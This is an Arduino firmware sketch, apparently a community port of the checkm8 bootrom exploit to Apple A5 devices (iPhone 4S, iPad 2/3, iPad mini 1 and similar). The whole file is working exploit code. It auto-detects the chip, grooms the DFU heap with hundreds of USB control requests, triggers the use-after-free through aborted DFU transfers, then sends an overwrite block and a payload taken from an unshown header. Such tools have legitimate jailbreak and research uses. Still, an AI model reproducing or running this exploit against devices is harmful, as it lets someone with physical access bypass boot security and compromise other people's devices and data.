/*
 * checkm8-a5 all-in-one (A5: S5L8940 / S5L8942 / S5L8945)
 *
 * One firmware for all three A5 SoCs: the CPID is read from the DFU serial
 * string and the matching payload/padding is selected at runtime.
 * Adds fail-stop on device STALL, auto-reset after a run, and re-arming only
 * after the bus has been seen empty.
 *
 * By PaperMo (Github@PaperM0), 2026
 * Based on LukeZGD/checkm8-a5 ("more stable" checkm8-a5 port),
 * which is based on the A5 port by a1exdandy & nyan_satan.
 * MIT License - see LICENSE.
 */
#include "Usb.h"
#include <avr/wdt.h>

// Combined build: 8940 / 8942 / 8945 in one firmware, CPID auto-detected from
// the DFU serial string. No per-SoC #define needed.
#include "constants3.h"

// After the exploit the board resets itself (watchdog) and waits for the next
// device. It only arms for a new run after it has seen the bus empty at least
// once, so the device that is still plugged in (now pwned) is not exploited
// again by mistake.
bool armed = true;
bool wait_reset = false;
bool waiting_dfu = false;
uint32_t last_desc_check = 0;

// 13 is onboard LED, feel free to set this to another value if needed
const uint8_t LED_PIN = 13;

/* Active profile, chosen at runtime from the device's CPID. */
const uint8_t *a5_payload = payload_8940;
uint16_t a5_payload_len = sizeof(payload_8940);
uint16_t a5_padding = padding_8940;
uint16_t detected_cpid = 0;

USB Usb;
USB_DEVICE_DESCRIPTOR desc_buf;
uint8_t rcode;
uint8_t last_state, state;
bool is_apple_dfu = false;
uint8_t serial_idx = 0xff;

/* Read the serial string and pull "CPID:XXXX" out of it. The DFU serial
   string looks like: CPID:8940 CPRV:21 ... SRTG:[IBOOT-838.3] */
uint16_t read_cpid_serial()
{
  uint8_t buf[128];
  uint8_t rc = Usb.getStrDescr(0, 0, sizeof(buf), serial_idx, 0x0409, buf);
  if(rc) return 0;
  uint8_t len = buf[0];
  if(len > sizeof(buf)) len = sizeof(buf);
  for(uint8_t i = 2; i + 16 < len; i += 2)
  {
    if(buf[i] == 'C' && buf[i+2] == 'P' && buf[i+4] == 'I' && buf[i+6] == 'D' && buf[i+8] == ':')
    {
      uint16_t v = 0;
      for(uint8_t j = 0; j < 4; j++)
      {
        uint8_t c = buf[i + 10 + j * 2];
        v <<= 4;
        if(c >= '0' && c <= '9') v |= (uint16_t)(c - '0');
        else if(c >= 'A' && c <= 'F') v |= (uint16_t)(c - 'A' + 10);
        else if(c >= 'a' && c <= 'f') v |= (uint16_t)(c - 'a' + 10);
        else return 0;
      }
      return v;
    }
  }
  return 0;
}

/* Pick the payload/padding for the detected SoC. Returns false if unknown. */
bool select_profile(uint16_t cpid)
{
  switch(cpid)
  {
    case 0x8940:
      a5_payload = payload_8940; a5_payload_len = sizeof(payload_8940);
      a5_padding = padding_8940; Serial.println(F("SoC: A5 8940 (iPhone 4S / iPad 2: iPad2,1 Wi-Fi, iPad2,2 GSM, iPad2,3 CDMA)")); return true;
    case 0x8942:
      a5_payload = payload_8942; a5_payload_len = sizeof(payload_8942);
      a5_padding = padding_8942; Serial.println(F("SoC: A5 8942 (iPad 2 Rev A: iPad2,4 / iPad mini 1: iPad2,5-7 / iPod touch 5: iPod5,1 / Apple TV 3,1)")); return true;
    case 0x8945:
      a5_payload = payload_8945; a5_payload_len = sizeof(payload_8945);
      a5_padding = padding_8945; Serial.println(F("SoC: A5 8945 (iPad 3: iPad3,1 Wi-Fi, iPad3,2 GSM, iPad3,3 CDMA)")); return true;
    default:
      return false;
  }
}

enum {
  CHECKM8_INIT_RESET,
  CHECKM8_HEAP_FENG_SHUI,
  CHECKM8_SET_GLOBAL_STATE,
  CHECKM8_HEAP_OCCUPATION,
  CHECKM8_END,
  CHECKM8_FAILED
};
uint8_t checkm8_state = CHECKM8_INIT_RESET;

uint8_t send_out(uint8_t * io_buf, uint8_t pktsize)
{
  Usb.bytesWr(rSNDFIFO, pktsize, io_buf);
  Usb.regWr(rSNDBC, pktsize);
  Usb.regWr(rHXFR, tokOUT);
  while(!(Usb.regRd(rHIRQ) & bmHXFRDNIRQ));
  Usb.regWr(rHIRQ, bmHXFRDNIRQ);
  uint8_t rcode = Usb.regRd(rHRSL) & 0x0f;
  return rcode;
}

void setup() {
  /* A watchdog reset leaves the WDT running; the Uno bootloader does not turn
     it off, so the sketch would reset every 15 ms forever. */
  wdt_disable();
  MCUSR = 0;
  Serial.begin(115200);
  Serial.println(F("checkm8 started"));
  Serial.println(F("A5 all-in-one 8940/8942/8945 auto-detect, auto-reset, fail-stop"));
  Serial.println(F("By PaperMo (Github@PaperM0) | base: LukeZGD/checkm8-a5 (MIT)"));
  if(Usb.Init() == -1)
    Serial.println(F("usb init error"));
  delay(200);
  pinMode(LED_PIN, OUTPUT);
}

void loop() {
  Usb.Task();
  state = Usb.getUsbTaskState();
  if(state != last_state)
  {
    //Serial.print(F("usb state: ")); Serial.println(state, HEX);
    last_state = state;
  }
  if(state == USB_STATE_ERROR)
  {
    Usb.setUsbTaskState(USB_ATTACHED_SUBSTATE_RESET_DEVICE);
  }
  /* Arm only once the bus has been seen empty. A board reset while the just
     pwned device is still plugged in must not re-run the exploit on it. */
  if(state == USB_DETACHED_SUBSTATE_WAIT_FOR_DEVICE || state == USB_STATE_DETACHED)
  {
    armed = true;
    waiting_dfu = false;
    is_apple_dfu = false;
    if(wait_reset)
    {
      Serial.println(F("Device removed - resetting board"));
      Serial.flush();
      delay(200);
      wdt_enable(WDTO_250MS);
      while(1) { } /* watchdog resets the board */
    }
  }
  if(state == USB_STATE_RUNNING && armed)
  {
    if(!is_apple_dfu)
    {
      /* Keep the bus alone and poll the descriptor: a device may be attached
         in normal/recovery mode and only enter DFU after a power cycle.
         The old code reset the bus and slept 5 s here, which kept interrupting
         DFU entry and produced no useful log. */
      if(millis() - last_desc_check < 300) return;
      last_desc_check = millis();

      Usb.getDevDescr(0, 0, 0x12, (uint8_t *) &desc_buf);
      if(desc_buf.idVendor != 0x5ac || desc_buf.idProduct != 0x1227)
      {
        if(!waiting_dfu)
        {
          waiting_dfu = true;
          Serial.print(F("waiting for DFU (vid=0x"));
          Serial.print(desc_buf.idVendor, HEX);
          Serial.print(F(" pid=0x"));
          Serial.print(desc_buf.idProduct, HEX);
          Serial.println(F(")..."));
        }
        return;
      }
      waiting_dfu = false;
      is_apple_dfu = true;
      serial_idx = desc_buf.iSerialNumber;
    }

    switch(checkm8_state)
    {
      case CHECKM8_INIT_RESET:
        detected_cpid = read_cpid_serial();
        Serial.print(F("CPID detected: 0x")); Serial.println(detected_cpid, HEX);
        if(!select_profile(detected_cpid))
        {
          Serial.println(F("Unsupported CPID - aborting"));
          checkm8_state = CHECKM8_FAILED;
          break;
        }
        for(int i = 0; i < 3; i++)
        {
          digitalWrite(LED_PIN, HIGH);
          delay(500);
          digitalWrite(LED_PIN, LOW);
          delay(500);
        }
        checkm8_state = CHECKM8_HEAP_FENG_SHUI;
        Usb.setUsbTaskState(USB_ATTACHED_SUBSTATE_RESET_DEVICE);
        break;
      case CHECKM8_HEAP_FENG_SHUI:
        heap_feng_shui();
        if(checkm8_state == CHECKM8_HEAP_FENG_SHUI)
        {
          checkm8_state = CHECKM8_SET_GLOBAL_STATE;
          Usb.setUsbTaskState(USB_ATTACHED_SUBSTATE_RESET_DEVICE);
        }
        break;
      case CHECKM8_SET_GLOBAL_STATE:
        set_global_state();
        if(checkm8_state == CHECKM8_SET_GLOBAL_STATE)
        {
          checkm8_state = CHECKM8_HEAP_OCCUPATION;
          Usb.setUsbTaskState(USB_ATTACHED_SUBSTATE_RESET_DEVICE);
        }
        //while(Usb.getUsbTaskState() != USB_DETACHED_SUBSTATE_WAIT_FOR_DEVICE) { Usb.Task(); }
        break;
      case CHECKM8_HEAP_OCCUPATION:
        heap_occupation();
        checkm8_state = CHECKM8_END;
        Usb.setUsbTaskState(USB_ATTACHED_SUBSTATE_RESET_DEVICE);
        break;
      case CHECKM8_END:
        digitalWrite(LED_PIN, HIGH);
        Serial.println(F("Done! unplug the device - board will reset for the next one"));
        checkm8_state = -1;
        armed = false;
        wait_reset = true;
        break;
      case CHECKM8_FAILED:
        digitalWrite(LED_PIN, LOW);
        Serial.println(F("FAILED - unplug the device, reset it to clean DFU, then try again"));
        checkm8_state = -1;
        armed = false;
        wait_reset = true;
        break;
    }
  }
}

uint8_t last_data_rcode = 0;

uint8_t heap_feng_shui_req(uint8_t sz, bool intok)
{
  uint8_t setup_rcode, data_rcode = 0;
  setup_rcode = Usb.ctrlReq_SETUP(0, 0, 0x80, 6, serial_idx, 3, 0x40a, sz);
  uint8_t io_buf[0x40];

  if(intok)
  {
    data_rcode = Usb.dispatchPkt(tokIN, 0, 0);
    uint8_t pktsize = Usb.regRd(rRCVBC);
    Usb.bytesRd(rRCVFIFO, pktsize, io_buf);
    Usb.regWr(rHIRQ, bmRCVDAVIRQ);
  }
  last_data_rcode = data_rcode;
  Serial.print(F("heap_feng_shui_req: setup status = ")); Serial.print(setup_rcode, HEX);
  Serial.print(F(", data status = ")); Serial.println(data_rcode, HEX);
  return setup_rcode;
}

void heap_feng_shui()
{
  Serial.println(F("1. heap feng-shui"));

  rcode = Usb.ctrlReq(0, 0, 2, 3, 0, 0, 0x80, 0, 0, 0, 0);
  Serial.print(F("Stall status: ")); Serial.println(rcode, HEX);
  
  Usb.regWr(rHCTL, bmRCVTOG1);
  int success = 0;
  int fails = 0;
  while(success != 620)
  {
    uint8_t sr = heap_feng_shui_req(0x80, true);
    if(sr == 0)
    {
      success++;
      fails = 0;
    }
    else
    {
      /* hrSTALL in the data phase (often together with hrJERR, 0xD) means the
         device stopped answering. Retrying only floods the serial port, so
         abort and report failure instead of looping forever. */
      if(last_data_rcode == hrSTALL)
      {
        Serial.print(F("FAILED: heap feng-shui - device STALL (setup=0x"));
        Serial.print(sr, HEX);
        Serial.print(F(" data=0x"));
        Serial.print(last_data_rcode, HEX);
        Serial.print(F(") after "));
        Serial.print(success);
        Serial.println(F(" requests"));
        checkm8_state = CHECKM8_FAILED;
        return;
      }
      if(++fails > 200)
      {
        Serial.print(F("FAILED: heap feng-shui no progress, success="));
        Serial.println(success);
        checkm8_state = CHECKM8_FAILED;
        return;
      }
    }
  }
  heap_feng_shui_req(0x81, true); // no leak

  /* a8 testing
  // heap_feng_shui_req(0xc0, true); // stall
  heap_feng_shui_req(0xc0, true); // leak
  for(int i = 0; i < 40; i++)
    heap_feng_shui_req(0xc1, true); // no leak
  */
}

void set_global_state()
{
  Serial.println(F("2. set global state"));

  uint8_t tmpbuf[0x40];
  memset(tmpbuf, 0xcc, sizeof(tmpbuf));

  rcode = Usb.ctrlReq_SETUP(0, 0, 0x21, 1, 0, 0, 0, 0x40);
  Usb.regWr(rHCTL, bmSNDTOG0);
  rcode = send_out(tmpbuf, 0x40);
  Serial.print(F("OUT pre-packet: ")); Serial.println(rcode, HEX);
  rcode = send_out(tmpbuf, 0x40);
  Serial.print(F("Send random 0x40 bytes: ")); Serial.println(rcode, HEX);
  rcode = Usb.dispatchPkt(tokINHS, 0, 0);
  Serial.print(F("Send random 0x40 bytes HS: ")); Serial.println(rcode, HEX);

  rcode = Usb.ctrlReq(0, 0, 0x21, 1, 0, 0, 0, 0, 0, 0, 0);
  Serial.print(F("Send zero length packet: ")); Serial.println(rcode, HEX);

  rcode = Usb.ctrlReq(0, 0, 0xA1, 3, 0, 0, 0, 6, 6, tmpbuf, 0);
  Serial.print(F("Send get status #1: ")); Serial.println(rcode, HEX);

  rcode = Usb.ctrlReq(0, 0, 0xA1, 3, 0, 0, 0, 6, 6, tmpbuf, 0);
  Serial.print(F("Send get status #2: ")); Serial.println(rcode, HEX);
  
  
  rcode = Usb.ctrlReq_SETUP(0, 0, 0x21, 1, 0, 0, 0, a5_padding + 0x40);
  uint8_t io_buf[0x40];
  for(int i = 0; i < ((a5_padding + 0x40) / 0x40); i++)
  {
    rcode = send_out(io_buf, 0x40);
    Serial.print(F("    data: ")); Serial.println(rcode, HEX);
    if(rcode)
    {
      Serial.print(F("FAILED: set global state - data error 0x"));
      Serial.println(rcode, HEX);
      checkm8_state = CHECKM8_FAILED;
      return;
    }
  }
}

void heap_occupation()
{
  Serial.println(F("3. heap occupation"));

  Usb.regWr(rHCTL, bmRCVTOG1);
  heap_feng_shui_req(0x81, true); // no leak

  //Serial.println(F("!!! Enable debugging/dump sram here !!!"));
  //delay(10000);
  
  uint8_t tmpbuf[0x40];

  Serial.println(F("overwrite sending ..."));
  rcode = Usb.ctrlReq_SETUP(0, 0, 0, 0, 0, 0, 0, 0x40);
  Serial.print(F("    SETUP: ")); Serial.println(rcode, HEX);
  //Usb.regWr(rHCTL, bmSNDTOG0);
  memset(tmpbuf, 0xcc, sizeof(tmpbuf));
  rcode = send_out(tmpbuf, 0x40);
  Serial.print(F("    OUT (pre packet): ")); Serial.println(rcode, HEX);
  for(int i = 0; i < 0x40; i++)
    tmpbuf[i] = pgm_read_byte(overwrite + i);
  rcode = send_out(tmpbuf, 0x40);
  Serial.print(F("    OUT: ")); Serial.println(rcode, HEX);

  Serial.println(F("payload sending ..."));
  rcode = Usb.ctrlReq_SETUP(0, 0, 0x21, 1, 0, 0, 0, a5_payload_len);
  Serial.print(F("    SETUP: ")); Serial.println(rcode, HEX);
  //Usb.regWr(rHCTL, bmSNDTOG0);
  memset(tmpbuf, 0xcc, sizeof(tmpbuf));
  rcode = send_out(tmpbuf, 0x40);
  Serial.print(F("    OUT (pre packet): ")); Serial.println(rcode, HEX);
  for(int i = 0; i < (int)a5_payload_len; i += 0x40)
  {
    for(int j = 0; j < 0x40; j++)
      tmpbuf[j] = pgm_read_byte(a5_payload + i + j); 
    rcode = send_out(tmpbuf, 0x40);
    Serial.print(F("    OUT: ")); Serial.println(rcode, HEX);
  }
}
